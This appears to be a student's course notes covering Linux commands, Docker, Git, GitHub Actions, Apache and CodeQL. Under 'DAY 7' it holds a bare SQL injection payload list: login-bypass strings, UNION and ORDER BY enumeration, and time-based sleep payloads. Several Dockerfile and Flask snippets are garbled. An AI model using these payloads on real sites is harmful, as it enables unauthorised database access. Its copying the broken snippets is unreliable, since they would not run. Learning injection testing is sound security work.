Sudo Su

password (root @kali)-[/home/tenet]

ls (does least out the folder)
pwd (print the current)

mousepad sahika.txt

cat sahika.txt

rwx-U (read write execute for users)
rwx-G (read write execute for group)
rwx-O(read write execute for others)
chmod u+rwx,g+rwx,o+rwx (adding)
chmod u-rwx,g-rwx,o-rwx(reducing)
mkdir (make directory)
cd (change directory)
cd.. (are help for jump to previous directory/folder) 

ls -a: Display hiddden files. Hidden files starts with a period(.) at the beginning.
ls -l: Displays permission to files and directories also displays otheradditional information. including owner name,group,file size. and the time of last modification.
ls -la: Displays permissions to files and directories,including hidden files.This is a combination of the other two options. 




 ** DOCKER**
  In DevOps,Docker is a platform that utilizes containerization to package and deploy applications. It allows developers to bundle their application code,runtime,system tools,libraries,and dependencies into a single unit called a container.
FROM alpine

run apk add-no-cache curl
CMD ["echo"' "Hello from Docker!]

docker build-t may-alpine-app
docker run my-alpine-app

docker build -t flask-app .
docker run -p 5000:5000 flask-app
1)mkdir myapp
2)cd myapp
3)touch Dockerfile
4)paste this code in Dockerfile

FROM python:3
WORKDIR /app
COPY./app
RUN

FROM python:
3WORKDIR / appCOPY
/ APPrun PIP INSTALL FLASKcmd
["python", "app.py"]
5)c reate app.py and paste the following content
from flask import Flask
app= Flask(_name_)

@app.rout("/")
defindex():
return "Hello, web from Docker!"

if_name_== "_main_":
app.run(host="0.0.0.0")

6)docker build -t flask-app.
docker run -p 5000:5000 flask-app 


**GIT**
   Git it is a free and open-source distributed version control system used for tracking changes in source code during software development.it allows developers to collaborate on projects ,manage different versions of their code and easily revert to previous states. Git is the most popular version control system and is considered the standard of software development. 

code
1) mkdir gitdemo
2) cd gitdemo
3) touch index.html app.css
4) git init
5) git add index.html or git add .
6) git commit -m 'Adding html and css'
7) rm index.html, touch app.js ans ls
8) git add .
9) git commit -m 'delete and update'
10) git log
11) git checkout "hash"
12) git branch

git config --list  git config --global user.name "My github username"
 git config --global user.email "My github Email"
 
1) docker container run -d --name nginx-1 -p 80:80 nginx
2) docker container ls
3) docker swarm init --advertise-addr=192.168.0.23
4) Copy the Swan command prompted!
5) Copy paste the swan command new instances
6) docker node ls

Git :--> git it a distributed version control system used to track changes in source code during software development. It allow multiple developers to work on a project simultaneously mange code history and collaboration efficiently.

GitHub :--> GitHub is a cloud based platform that hosts git repositories and provides tools for collaboration, version control and project management . It supports features like pull requests, issues, and GitHub Actions for CI/CD.

Docker :--> Docker is a platform that enables developers to package applications into containers-lightweight, portable, and self-sufficient units that include everything needed to run the application (code, runtime, libraries, etc..).

Virtualization :--> Virtualization is the process of creating virtual instances of computing resources, such as operating systems, servers, or storage, on a single physical hardware system using a hypervisor.

Container :--> A container is a lightweight, portable, and isolated environment that runs a piece of software and all its dependencies. Unlike virtual machines, containers share the host OS kernel, making them faster and more resource-efficient.

Hypervisor :--> A hypervisor (also called a virtual Machine monitor or VMM) is a software layer that enables the creation and management of virtual machines (VMs) by allocating physical resources to each VM.

SPLINTER CODE name: Super-Linter

on: push

permissions: # Explicit permissions (recommended by Checkov) contents: read

jobs: super-lint: name: Lint code base runs-on: ubuntu-latest

steps:
  - name: Checkout code
    uses: actions/checkout@v2

  - name: Run Super-Linter
    uses: github/super-linter@v6
    env:
      DEFAULT_BRANCH: main
      GITHUB_TOKEN: ${{ secrets.GITHUB_TOKEN }}
OR name: Super-Linter

on: push

permissions: contents: read

jobs: super-lint: name: Lint code base runs-on: ubuntu-latest

steps:
  - name: Checkout code
    uses: actions/checkout@v4

  - name: Run Super-Linter
    uses: github/super-linter@v6
    env:
      DEFAULT_BRANCH: main
      GITHUB_TOKEN: ${{ secrets.GITHUB_TOKEN }}
      VALIDATE_ALL_CODEBASE: 
true

HTML CODE :

<title>Welcome</title>
Welcome
VS CODE:
1)first create a folder name "micro services".
2)In VS code, click on a file.
3)click on "open folder". 
4)then select the folder "micro services". 
5)Click the extension 
6)and search there "go". 
7)then we file the option go ,click on this. 
8)install the go in chrome "go download". 
9)login in go.
10) create a file name "main.go". 
11) in main.go file write the code, CODE: import (### "fmt" "log" "net/http" ) 
func main()
 { 
http.HandleFunc("/", func(w http.ResponseWriter, r *http.Request)
 { switch r.URL.Path { case "/hello": fmt.Fprintf(w, "Hello, World!") case "/name": fmt.Fprintf(w, "Sahika pathan") case "/RegNumber": fmt.Fprintf(w, "18") case "/Department": fmt.Fprintf(w, "BCA") case "/Color": fmt.Fprintf(w, "Black") default: http.NotFound(w, r) 
} })

fmt.Printf("Server running (port=8080), route: http://localhost:8080/hello\n")
if err := http.ListenAndServe(":8080", nil); err != nil {

	log.Fatal(err)
}}
Step1- cd/var/www/html 
Step2- Add an index.html file in this directory 
Step3- systemctl start apache2 
Step4- ifconfig 
Step5- systemd/system/apache2.service;en> Active 
Step6- systemctl stop apache2 
Step7- service apache2 start 
Step8- service apache2 status 
Step9- service apache2 stop

/ - The top-level directory is the root file system and contains all the files required to boot the operating system before other file systems are mounted, as well as the file required to boot other file systems. After boot, all of the other file system are mounted are standard mount points as sub directories of the root.

1) bin:--> contains essential commands. 
2) boot:-->consists of the static boot loader, kernel executable, and files required to boot the Linux OS. 
3) dev:-->contains device files to facilitate access to every hardware device attached to the system. 
4) etc:-->local system configuration files. configuration files for installed applications may be saved here as well.
5) home:-->Each user on the system has a sub directory here for the storage.
6) lib:-->Shared library files that are required for system boot. 
7) mnt:-->Temporary mount point for regular file system. 
8) opt:-->optional files such as third-party tools can be saved here. 
9) root:-->The home directory for the root user. 
10) sbin:-->The directory contains executable used for system administration(binary system files). 
11) tmp:-->The operating system and many programs use this directory to store temporary files. This directory is generally cleared upon system boot and may be deleted at other times without any warning.

DAY 6
GITHUB COMMANDS : 
1. Initializes a new Git repository in your local folder. Run this inside the folder that
contains your webpage.
git init

2. Sets your Git identity. Required once per machine.
git config --global user.name "Your Name"
git config --global user.email "you@example.com"

3. Adds all modified/created files to the staging area (prepares them to be committed).
git add .

4. Commits the changes with a message (a snapshot of your current work)
git commit -m "Your commit message"

5. Links your local repo to GitHub remote repo. Replace with your actual repo URL.
git remote add origin https://github.com/yourusername/your-repo.git

6. Verifies the connected remote repository.
git remote -v

7. Pushes your local code to GitHub’s main branch for the first time (the -u links your
local and remote branch).
git push -u origin main

8. Pushes changes after the initial -u is set.
git push

9. Pulls the latest code from GitHub into your local project. Resolves if others have
updated the repo.
git pull

10. Downloads a GitHub repo to your local system.
git clone https://github.com/username/repo.git

11. Shows the status of your files (tracked, modified, untracked).
git status

12. Shows commit history.
git log

13. Shows the changes between commits or your working directory and the last commit.
git diff

14. Lists all branches and highlights the current one.
git branch

15. Creates a new branch.
git branch branch_name

16. Switches to another branch.
git checkout branch_name

17. Merges another branch into your current branch.
git merge branch_name

18. Discards changes in the working directory (uncommitted).
git restore filename

19. Unstages a file (removes it from staging area)
git reset HEAD filename

20. Resets the entire project to the last commit (DANGEROUS!).
git reset --hard

21. Temporarily saves your work and resets working directory.
git stash

22. Restores the saved stash.
git stash pop

23. Tags a version release (useful in production).
git tag v1.0

Example Flow to Upload Your Webpage to GitHub
cd your-project-folder
git init
git add .
git commit -m "Initial commit"
git remote add origin https://github.com/username/repo-name.git
git branch -M main
git push -u origin main

GitHub Container Registry (GHCR) using GitHub Actions
Docker file:
FROM python:3.9-slim
WORKDIR /app
COPY requirements.txt .
RUN pip install -r requirements.txt
COPY . .
EXPOSE 5000
CMD ["python", "app.py"]
GitHub Container Registry (GHCR) using GitHub
Actions
Docker file:
FROM python:3.9-slim
WORKDIR /app
COPY requirements.txt .
RUN pip install -r requirements.txt
COPY . .
EXPOSE 5000
CMD ["python", "app.py"]

app.py
from flask import Flask, jsonify
import datetime
import random
app = Flask(name)
@app.route("/")
def home():
return "

🚀DevOps Dashboard API
Try /status to see CI/CD pipeline info.
@app.route("/status")
def status():
stages = ["Build", "Test", "Deploy"]
results = ["Success", "Failed", "Running", "Queued"]

if name == "main":
app.run(host="0.0.0.0", port=5000)

requirements.txt : 
Flask==2.3.2

.github/workflows/docker-buid.yml

name: Docker CI/CD
on:
push:
branches: [main] # Triggers when pushing to the main branch
jobs:
build-and-push:
runs-on: ubuntu-latest

Save Docker name and password in Secrets
Secret Name     : Value
DOCKER_USERNAME : uname
DOCKER_PASSWORD : (your Docker password or token)

Hosting :
https://railway.app
https://render.com

DAY 7
🔁CI (Continuous Integration)
A development practice where developers frequently merge code changes into a shared
repository. Each merge triggers automated builds and tests to detect issues early.
🚀CD (Continuous Deployment / Continuous Delivery)

🔄Pipeline
A set of automated steps to build, test, and deploy code. It defines the flow from code
commit to production deployment, often consisting of multiple stages (build → test →
deploy).

🐳Docker Hub
A cloud-based registry service by Docker where users can find, share, store, and manage
Docker container images.

🔒Private Registries
Docker image repositories that are not public. Organizations use them to securely store
and distribute proprietary images (e.g., Amazon ECR, GitHub Container Registry, Harbor).

📤📥Pushing and Pulling Images
Push: Upload a local Docker image to a remote registry.
Pull: Download a Docker image from a registry to your local machine.

🏗Multi-Stage Builds
A Dockerfile technique where multiple FROM instructions are used to create cleaner,
smaller images by separating build and runtime environments. Great for optimizing image
size and security.

GitHub Actions Basics
Workflows: YAML files that define automated processes (CI/CD).
Jobs: A group of steps that run in the same environment.
Steps: Individual tasks like checking out code, installing dependencies, or running tests.
Triggers: Events that initiate workflows, like push , pull_request , or schedule .

Docker Deployment Methods
Local Deployment: Running Docker containers on your development machine or onprem servers.
Cloud Deployment: Deploying containers on cloud platforms (AWS, Azure, GCP)
using services like ECS, AKS, GKE, or AppRunner.

🟢🔵Blue-Green Deployment
Maintains two environments (Blue and Green). One is live while the other is idle. You
deploy to the idle one and switch traffic to it once verified, ensuring zero downtime.

🐤Canary Deployment
Releases new updates to a small subset of users before rolling it out to everyone. It’s a
way to test in production without impacting all users.

🔁Rolling Deployment
Updates instances in batches without downtime. Gradually replaces old versions with
new ones, reducing risk while keeping the system available.

☁️Cloud Provisioning Basics
EC2 (Elastic Compute Cloud): A virtual server in AWS used to run applications.
Firewall Rules: Security rules that control inbound/outbound traffic to instances.
Ports: Communication endpoints (e.g., port 80 for HTTP, 443 for HTTPS, 22 for SSH)
that must be open for specific services to work.

DAY 7 : 
'
''
`
``
,
"
""
/
//
\
\\
;
' or "
-- or # 
' OR '1
' OR 1 -- -
" OR "" = "
" OR 1 = 1 -- -
' OR '' = '
'='
'LIKE'
'=0--+
 OR 1=1
' OR 'x'='x
' AND id IS NULL; --
'''''''''''''UNION SELECT '2
%00
/*…*/ 
+		addition, concatenate (or space in url)
||		(double pipe) concatenate
%		wildcard attribute indicator

@variable	local variable
@@variable	global variable


# Numeric
AND 1
AND 0
AND true
AND false
1-false
1-true
1*56
-2


1' ORDER BY 1--+
1' ORDER BY 2--+
1' ORDER BY 3--+

1' ORDER BY 1,2--+
1' ORDER BY 1,2,3--+

1' GROUP BY 1,2,--+
1' GROUP BY 1,2,3--+
' GROUP BY columnnames having 1=1 --


-1' UNION SELECT 1,2,3--+
' UNION SELECT sum(columnname ) from tablename --


-1 UNION SELECT 1 INTO @,@
-1 UNION SELECT 1 INTO @,@,@

1 AND (SELECT * FROM Users) = 1	

' AND MID(VERSION(),1,1) = '5';

' and 1 in (select min(name) from sysobjects where xtype = 'U' and name > '.') --


Finding the table name


Time-Based:
,(select * from (select(sleep(10)))a)
%2c(select%20*%20from%20(select(sleep(10)))a)
';WAITFOR DELAY '0:0:30'--

Comments:

#	    Hash comment
/*  	C-style comment
-- -	SQL comment
;%00	Nullbyte
`	    Backtick
Generic Error Based Payloads
 OR 1=1
 OR 1=0
 OR x=x
 OR x=y
 OR 1=1#
 OR 1=0#
 OR x=x#
 OR x=y#
 OR 1=1-- 
 OR 1=0-- 
 OR x=x-- 
 OR x=y-- 
 OR 3409=3409 AND ('pytW' LIKE 'pytW
 OR 3409=3409 AND ('pytW' LIKE 'pytY
 HAVING 1=1
 HAVING 1=0
 HAVING 1=1#
 HAVING 1=0#
 HAVING 1=1-- 
 HAVING 1=0-- 
 AND 1=1
 AND 1=0
 AND 1=1-- 
 AND 1=0-- 
 AND 1=1#
 AND 1=0#
 AND 1=1 AND '%'='
 AND 1=0 AND '%'='
 AND 1083=1083 AND (1427=1427
 AND 7506=9091 AND (5913=5913
 AND 1083=1083 AND ('1427=1427
 AND 7506=9091 AND ('5913=5913
 AND 7300=7300 AND 'pKlZ'='pKlZ
 AND 7300=7300 AND 'pKlZ'='pKlY
 AND 7300=7300 AND ('pKlZ'='pKlZ
 AND 7300=7300 AND ('pKlZ'='pKlY
 AS INJECTX WHERE 1=1 AND 1=1
 AS INJECTX WHERE 1=1 AND 1=0
 AS INJECTX WHERE 1=1 AND 1=1#
 AS INJECTX WHERE 1=1 AND 1=0#
 AS INJECTX WHERE 1=1 AND 1=1--
 AS INJECTX WHERE 1=1 AND 1=0--
 WHERE 1=1 AND 1=1
 WHERE 1=1 AND 1=0
 WHERE 1=1 AND 1=1#
 WHERE 1=1 AND 1=0#
 WHERE 1=1 AND 1=1--
 WHERE 1=1 AND 1=0--
 ORDER BY 1-- 
 ORDER BY 2-- 
 ORDER BY 3-- 
 ORDER BY 4-- 
 ORDER BY 5-- 
 ORDER BY 6-- 
 ORDER BY 7-- 
 ORDER BY 8-- 
 ORDER BY 9-- 
 ORDER BY 10-- 
 ORDER BY 11-- 
 ORDER BY 12-- 
 ORDER BY 13-- 
 ORDER BY 14-- 
 ORDER BY 15-- 
 ORDER BY 16-- 
 ORDER BY 17-- 
 ORDER BY 18-- 
 ORDER BY 19-- 
 ORDER BY 20-- 
 ORDER BY 21-- 
 ORDER BY 22-- 
 ORDER BY 23-- 
 ORDER BY 24-- 
 ORDER BY 25-- 
 ORDER BY 26-- 
 ORDER BY 27-- 
 ORDER BY 28-- 
 ORDER BY 29-- 
 ORDER BY 30-- 
 ORDER BY 31337-- 
 ORDER BY 1# 
 ORDER BY 2# 
 ORDER BY 3# 
 ORDER BY 4# 
 ORDER BY 5# 
 ORDER BY 6# 
 ORDER BY 7# 
 ORDER BY 8# 
 ORDER BY 9# 
 ORDER BY 10# 
 ORDER BY 11# 
 ORDER BY 12# 
 ORDER BY 13# 
 ORDER BY 14# 
 ORDER BY 15# 
 ORDER BY 16# 
 ORDER BY 17# 
 ORDER BY 18# 

**DAY 8 :**
1.Go to the gitHub
2.Create new repository "CodeQL"
3.Click on create new file.
4.Add file named as ".github/workflows/codeql_analysis.yml" and this code 
CODE : 
name: "CodeQL"

on:
  push:
    branches: [ "main" ]
  pull_request:
    # The branches below must be a subset of the branches above
    branches: [ "main" ]
  schedule:
    - cron: '0 3 * * 1'  # every Monday at 3 AM

jobs:
  analyze:
    name: Analyze
    runs-on: ubuntu-latest

    permissions:
      actions: read
      contents: read
      security-events: write

    strategy:
      fail-fast: false
      matrix:
        language: [ 'python' ]

    steps:
    - name: Checkout repository
      uses: actions/checkout@v4

    - name: Initialize CodeQL
      uses: github/codeql-action/init@v3
      with:
        languages: ${{ matrix.language }}

    - name: Autobuild
      uses: github/codeql-action/autobuild@v3

    - name: Perform CodeQL Analysis
      uses: github/codeql-action/analyze@v3
 
